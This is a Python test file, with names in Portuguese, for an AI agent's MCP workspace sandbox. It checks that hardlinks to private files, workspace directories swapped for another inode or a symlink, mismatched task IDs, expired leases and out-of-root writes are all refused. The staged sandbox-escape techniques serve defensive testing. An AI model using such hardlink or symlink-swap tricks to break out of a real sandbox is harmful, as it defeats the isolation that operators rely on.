def test_health_com_hardlink_nao_rebenta(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a").write_text("a")
    priv = tmp_path / "priv"
    priv.mkdir()
    c = priv / "c"
    c.write_text("c")
    os.link(c, ws / "h")
    reg = _reg(tmp_path)
    mgr = _mgr(tmp_path, ws, reg)
    info = mgr.health("p1")
    assert info["reachable"] is False and "workspace" in info["error"].lower()
    mgr.shutdown_all()


def test_cleanup_recupera_root_sem_permissao(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a").write_text("a")
    from agent.mcp.workspace import WorkspaceSandbox

    sandbox = WorkspaceSandbox.create(ws, "rw")
    os.chmod(sandbox.root, 0o500)
    root = sandbox.root
    sandbox.close(sync=False)
    assert not root.exists()


def test_copia_tem_inode_e_nlink_independentes(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a").write_text("a")
    from agent.mcp.workspace import WorkspaceSandbox

    sandbox = WorkspaceSandbox.create(ws, "rw")
    try:
        a = os.stat(ws / "a")
        b = os.stat(sandbox.root / "a")
        assert a.st_ino != b.st_ino and b.st_nlink == 1
    finally:
        sandbox.close(sync=False)


# ---------------------------------------------------------------------------
# MEDIUM-03: binding exato entre autorização, sandbox e write-back
# ---------------------------------------------------------------------------


def _bound_mgr(tmp_path, ws, *, roots=None, task_id="t1", reg=None, log=None):
    reg = reg or _reg(tmp_path)
    return McpManager(
        registry=reg,
        working_directory=ws,
        event_log=log,
        workspace_roots=(ws,) if roots is None else roots,
        task_id=task_id,
    )


def test_binding_rejeita_root_extra_do_pedido(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("a")
    other = tmp_path / "other"
    other.mkdir()
    mgr = _bound_mgr(tmp_path, ws)
    try:
        ok, _, err = mgr.invoke(
            "p1",
            "read",
            {"path": "/workspace/a.txt"},
            read_only=True,
            task_id="t1",
            workspace_roots=(ws, other),
        )
        assert not ok and "não coincidem" in err
        assert mgr._clients == {}
    finally:
        mgr.shutdown_all()


def test_binding_rejeita_task_diferente(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("a")
    mgr = _bound_mgr(tmp_path, ws, task_id="t1")
    try:
        ok, _, err = mgr.invoke(
            "p1", "read", {"path": "/workspace/a.txt"}, read_only=True, task_id="t2"
        )
        assert not ok and "task" in err.lower()
        assert mgr._clients == {}
    finally:
        mgr.shutdown_all()


def test_binding_rejeita_workspace_substituido(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("a")
    mgr = _bound_mgr(tmp_path, ws)
    try:
        ok, out, err = mgr.invoke(
            "p1", "read", {"path": "/workspace/a.txt"}, read_only=True, task_id="t1"
        )
        assert ok and out == "a", err
        # substituir o directório por outro inode no mesmo pathname
        os.rename(ws, tmp_path / "ws-old")
        ws.mkdir()
        (ws / "a.txt").write_text("novo")
        ok, _, err = mgr.invoke(
            "p1", "read", {"path": "/workspace/a.txt"}, read_only=True, task_id="t1"
        )
        assert not ok and "substituído" in err.lower()
    finally:
        mgr.shutdown_all()


def test_binding_rejeita_workspace_trocado_por_symlink(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("a")
    mgr = _bound_mgr(tmp_path, ws)
    try:
        ok, _, _ = mgr.invoke(
            "p1", "read", {"path": "/workspace/a.txt"}, read_only=True, task_id="t1"
        )
        assert ok
        os.rename(ws, tmp_path / "ws-real")
        os.symlink(tmp_path / "ws-real", ws)
        ok, _, err = mgr.invoke(
            "p1", "read", {"path": "/workspace/a.txt"}, read_only=True, task_id="t1"
        )
        assert not ok and "symlink" in err.lower()
    finally:
        mgr.shutdown_all()


def test_binding_sobrevive_a_drop_e_shutdown(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("a")
    mgr = _bound_mgr(tmp_path, ws)
    try:
        for action in ("drop", "shutdown"):
            ok, _, err = mgr.invoke(
                "p1", "read", {"path": "/workspace/a.txt"}, read_only=True, task_id="t1"
            )
            assert ok, err
            if action == "drop":
                mgr._drop("p1")
            else:
                mgr.shutdown_all()
        ok, _, err = mgr.invoke(
            "p1", "read", {"path": "/workspace/a.txt"}, read_only=True, task_id="t1"
        )
        assert ok, err
    finally:
        mgr.shutdown_all()


def test_binding_recusa_workspace_fora_das_roots_no_write(tmp_path):
    ws_task = tmp_path / "task"
    ws_task.mkdir()
    ws_srv = tmp_path / "srv"
    ws_srv.mkdir()
    reg_path = tmp_path / "registry.json"
    reg_path.write_text(
        json.dumps(
            {
                "servers": {
                    "p1": {
                        "command": [sys.executable, str(_script(tmp_path))],
                        "enabled": True,
                        "network": False,
                        "risk_profile": "TRUSTED_LOCAL",
                        "workspace_mode": "rw",
                        "cwd": str(ws_srv),
                    }
                }
            }
        )
    )
    mgr = McpManager(
        registry=McpRegistry(overlay_path=reg_path),
        working_directory=ws_task,
        workspace_roots=(ws_task,),
        task_id="t1",
    )
    try:
        ok, _, err = mgr.invoke(
            "p1",
            "write",
            {"path": "/workspace/evil.txt", "text": "x"},
            read_only=False,
            task_id="t1",
            workspace_roots=(ws_task,),
        )
        assert not ok and "workspace" in err.lower()
        assert not (ws_srv / "evil.txt").exists()
        assert not (ws_task / "evil.txt").exists()
    finally:
        mgr.shutdown_all()


def test_binding_roots_invalidas_falham_fechado(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    mgr = _bound_mgr(tmp_path, ws)
    try:
        ok, _, err = mgr.invoke(
            "p1",
            "read",
            {"path": "/workspace/a.txt"},
            read_only=True,
            task_id="t1",
            workspace_roots=(tmp_path / "inexistente",),
        )
        assert not ok and "coincidem" in err
    finally:
        mgr.shutdown_all()


def test_discovery_com_manager_ligado_nao_usa_env(tmp_path, monkeypatch):
    ws = tmp_path / "ws"
    ws.mkdir()
    other = tmp_path / "other"
    other.mkdir()
    reg_path = tmp_path / "registry.json"
    reg_path.write_text(
        json.dumps(
            {
                "servers": {
                    "p1": {
                        "command": [sys.executable, str(_script(tmp_path))],
                        "enabled": True,
                        "network": False,
                        "risk_profile": "TRUSTED_LOCAL",
                        "workspace_mode": "ro",
                        "cwd": str(other),
                    }
                }
            }
        )
    )
    monkeypatch.setenv("AI_WORKSPACE_ROOTS", str(other))
    mgr = McpManager(
        registry=McpRegistry(overlay_path=reg_path),
        working_directory=ws,
        workspace_roots=(ws,),
        task_id="t1",
    )
    try:
        tools = mgr.discover_tools()
        assert tools == []
        assert mgr._clients == {}
        assert mgr._workspaces == {}
    finally:
        mgr.shutdown_all()


def test_shutdown_nao_faz_writeback_se_workspace_mudou(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("a")
    log = EventLog(tmp_path / "logs", "t-change")
    mgr = _bound_mgr(tmp_path, ws, log=log)
    try:
        ok, _, err = mgr.invoke(
            "p1", "read", {"path": "/workspace/a.txt"}, read_only=True, task_id="t1"
        )
        assert ok, err
        # escrita pendente na cópia privada
        (mgr._workspaces["p1"].root / "novo.txt").write_text("pendente")
        os.rename(ws, tmp_path / "ws-old")
        ws.mkdir()
        mgr.shutdown_all()
        assert not (ws / "novo.txt").exists()
        assert any(
            e.get("event") == "mcp.workspace_conflict" for e in log.read()
        )
    finally:
        mgr.shutdown_all()


def test_lease_de_outra_task_e_recusada(tmp_path):
    from agent import runtime_exec

    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("a")
    mgr = McpManager(
        registry=_reg(tmp_path), working_directory=ws, workspace_roots=(ws,)
    )
    runtime_exec._disable_test_leases()
    try:
        lid = runtime_exec.issue_lease(
            task_id="outra", tool="*", network="none", workspace=str(ws), max_uses=2
        )
        with runtime_exec.lease_context(lid, task_id="outra"):
            ok, _, err = mgr.invoke(
                "p1",
                "read",
                {"path": "/workspace/a.txt"},
                read_only=True,
                task_id="minha",
                workspace_roots=(ws,),
            )
        assert not ok and "task" in err.lower()
    finally:
        runtime_exec._enable_test_leases()
        mgr.shutdown_all()


def test_lease_expirada_e_recusada(tmp_path, monkeypatch):
    from agent import runtime_exec

    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("a")
    mgr = McpManager(
        registry=_reg(tmp_path), working_directory=ws, workspace_roots=(ws,)
    )
    runtime_exec._disable_test_leases()
    try:
        lid = runtime_exec.issue_lease(
            task_id="t1", tool="*", network="none", workspace=str(ws), ttl=300
        )
        real = runtime_exec.time.monotonic
        monkeypatch.setattr(runtime_exec.time, "monotonic", lambda: real() + 10_000)
        with runtime_exec.lease_context(lid, task_id="t1"):
            ok, _, err = mgr.invoke(
                "p1",
                "read",
                {"path": "/workspace/a.txt"},
                read_only=True,
                task_id="t1",
                workspace_roots=(ws,),
            )
        assert not ok and "expirada" in err.lower()
    finally:
        runtime_exec._enable_test_leases()
        mgr.shutdown_all()


def test_timeout_nao_faz_writeback_nem_reporta_sucesso(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "a.txt").write_text("a")
    mgr = _bound_mgr(tmp_path, ws)
    try:
        ok, _, err = mgr.invoke(
            "p1",
            "slow",
            {"path": "/workspace/late.txt", "seconds": 2, "text": "x"},
            read_only=False,
            task_id="t1",
            timeout=0.3,
            workspace_roots=(ws,),
        )
        assert not ok and "timeout" in err.lower()
        assert not (ws / "late.txt").exists()
        assert "p1" not in mgr._workspaces
        assert not list(ws.glob(".luna-writeback-*"))
    finally:
        mgr.shutdown_all()
